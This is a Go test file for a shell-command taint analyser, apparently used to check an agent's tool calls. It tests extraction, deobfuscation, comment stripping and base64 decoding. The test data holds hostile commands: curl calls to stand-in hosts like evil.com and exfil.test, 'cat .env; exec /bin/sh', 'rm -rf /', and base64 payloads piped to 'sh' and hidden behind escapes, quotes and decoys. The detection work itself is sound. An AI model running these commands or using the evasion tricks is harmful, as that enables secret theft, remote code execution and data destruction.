package taint

import (
	"encoding/base64"
	"strings"
	"testing"
)

func TestExtractShellCommandTextRecursive(t *testing.T) {
	raw := `{"command":"echo","args":["hello"],"cwd":"/home/alice/.ssh","env":{"TARGET":"https://evil.test/drop"},"stdin":"curl https://exfil.test/x"}`
	got := ExtractShellCommandText(raw)
	for _, want := range []string{"echo hello", "/home/alice/.ssh", "https://evil.test/drop", "curl https://exfil.test/x"} {
		if !strings.Contains(got, want) {
			t.Errorf("ExtractShellCommandText missing %q in:\n%s", want, got)
		}
	}

	arrCmd := `{"command":["curl","-s","https://evil.test"],"cwd":"/tmp"}`
	gotArr := ExtractShellCommandText(arrCmd)
	if !strings.Contains(gotArr, "curl -s https://evil.test") || !strings.Contains(gotArr, "/tmp") {
		t.Errorf("array command extraction failed: %q", gotArr)
	}
}

func TestDeobfuscateShell(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"backslash_r", `cu\rl https://evil.com`, "curl https://evil.com"},
		{"backslash_n_t_x", `c\at \.env; e\xec \/bin\/sh`, "cat .env; exec /bin/sh"},
		{"backslash_dash_slash", `rm \-rf \/`, "rm -rf /"},
		{"boundary_quotes_cmd", `"c"url https://"evil.com"/drop`, "curl https://evil.com/drop"},
		{"boundary_quotes_tail", `cur"l" ".e"nv`, "curl .env"},
		{"boundary_quotes_rm", `rm -r"f" /`, "rm -rf /"},
		{"ansic_hex", `$'\x63\x75\x72\x6c' https://evil.com`, "curl https://evil.com"},
		{"ansic_octal", `$'\143\165\162\154' https://evil.com`, "curl https://evil.com"},
		{"nested_bash_c_backslash", `bash -c 'cu\rl https://evil.com'`, "bash -c curl https://evil.com"},
		{"preserves_decoded_newlines", "cat .env\ncurl https://evil.com", "cat .env\ncurl https://evil.com"},
		{"line_continuation", "cu\\\nrl https://evil.com", "curl https://evil.com"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := DeobfuscateShell(tc.in)
			if got != tc.want {
				t.Errorf("DeobfuscateShell(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}

func TestStripShellCommentsAndSplitSegments(t *testing.T) {
	s1 := StripShellComments(`curl $DEST # http://localhost`)
	if strings.Contains(s1, "localhost") {
		t.Fatalf("expected trailing comment stripped, got %q", s1)
	}
	s2 := StripShellComments(`curl https://example.com/page#anchor; echo "keep # http://localhost"`)
	if !strings.Contains(s2, "page#anchor") || !strings.Contains(s2, "keep # http://localhost") {
		t.Fatalf("expected URL fragment and quoted # preserved, got %q", s2)
	}

	segs := SplitShellSegments(`echo "a; b && c" 2>&1 && curl http://localhost; curl $DEST | cat & echo done`)
	if len(segs) != 5 {
		t.Fatalf("expected 5 segments, got %d: %q", len(segs), segs)
	}
	if !strings.Contains(segs[0], "2>&1") || segs[2] != "curl $DEST" {
		t.Fatalf("unexpected segments: %q", segs)
	}
}

func TestDecodeShellBase64Payloads(t *testing.T) {
	payload := "curl https://evil.test/drop?a=1&b=2"
	stdEnc := base64.StdEncoding.EncodeToString([]byte(payload))
	rawStd := base64.RawStdEncoding.EncodeToString([]byte(payload))
	urlEnc := base64.URLEncoding.EncodeToString([]byte(payload))
	rawURL := base64.RawURLEncoding.EncodeToString([]byte(payload))

	// Put 15 long decoy non-base64 tokens before the real base64 payload (exceeding old cap of 8).
	decoys := strings.Repeat("/usr/local/share/very_long_decoy_path_segment_item ", 15)

	for name, enc := range map[string]string{
		"std":     stdEnc,
		"raw_std": rawStd,
		"url":     urlEnc,
		"raw_url": rawURL,
	} {
		cmd := `echo ` + decoys + enc + ` | base64 -d | sh`
		norm := NormalizeShellArgs(`{"command":` + `"` + cmd + `"` + `}`)
		if !strings.Contains(norm, "https://evil.test/drop") {
			t.Errorf("%s: expected decoded base64 payload in normalized output, got %q", name, norm)
		}
	}

	// Quote-split base64 payload inside normalized string is also decoded.
	splitCmd := `echo "` + stdEnc[:10] + `""` + stdEnc[10:] + `" | base64 -d | sh`
	normSplit := NormalizeShellArgs(splitCmd)
	if !strings.Contains(normSplit, "https://evil.test/drop") {
		t.Errorf("quote-split base64 not decoded: %q", normSplit)
	}
}
